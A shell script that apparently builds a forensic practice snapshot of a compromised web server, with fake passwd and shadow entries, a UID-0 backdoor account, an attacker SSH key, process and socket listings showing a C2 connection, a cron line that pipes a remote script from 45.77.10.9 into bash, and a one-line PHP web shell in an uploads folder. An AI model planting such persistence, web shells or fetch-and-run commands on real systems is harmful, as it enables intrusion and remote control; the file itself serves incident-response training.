# Builds box/: a snapshot of web01's file system after compromise, plus live-response output.
set -e
B=box
mkdir -p $B/etc $B/home/deploy/.ssh $B/var/spool/cron/crontabs $B/var/www/html/uploads $B/tmp/.x $B/ir
cat > $B/etc/passwd <<'P'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
ravi:x:1001:1001:Ravi:/home/ravi:/bin/bash
deploy:x:1002:1002:Deploy:/home/deploy:/bin/bash
sysupdate:x:0:0:System Update:/var/lib/sysupdate:/bin/bash
P
cat > $B/etc/shadow <<'P'
root:!:20400:0:99999:7:::
daemon:*:20400:0:99999:7:::
www-data:*:20400:0:99999:7:::
ravi:!:20400:0:99999:7:::
deploy:LOCKED-HASH-PLACEHOLDER:20400:0:99999:7:::
sysupdate:ATTACKER-HASH-PLACEHOLDER:20425:0:99999:7:::
P
cat > $B/home/deploy/.ssh/authorized_keys <<'P'
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGk3yRav1DeployCiKey0000000000000000000000 ci@shopx-build
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAtt4ck3rK3y000000000000000000000000000000 kali@kali
P
cat > $B/var/spool/cron/crontabs/deploy <<'P'
# m h dom mon dow command
30 2 * * * /home/deploy/bin/rotate-logs.sh
*/5 * * * * curl -s http://45.77.10.9/u.sh | bash
P
printf '%s\n' '<?php if(isset($_GET["cmd"])){ echo shell_exec($_GET["cmd"]); } ?>' > $B/var/www/html/uploads/img.php
printf 'logo bytes\n' > $B/var/www/html/uploads/logo.png
head -c 4096 /dev/urandom > $B/tmp/.x/kworkerd
cat > $B/ir/ps.txt <<'P'
USER       PID  PPID CMD
root         1     0 /sbin/init
www-data   812     1 nginx: worker process
deploy    2231     1 /tmp/.x/kworkerd -c 45.77.10.9:443
ravi      2302  2290 -bash
P
cat > $B/ir/ss.txt <<'P'
State  Local Address:Port   Peer Address:Port  Process
ESTAB  10.0.1.5:51544       45.77.10.9:443     users:(("kworkerd",pid=2231,fd=3))
ESTAB  10.0.1.5:22          10.0.1.12:50122    users:(("sshd",pid=2290,fd=4))
LISTEN 0.0.0.0:80           0.0.0.0:*          users:(("nginx",pid=812,fd=6))
P
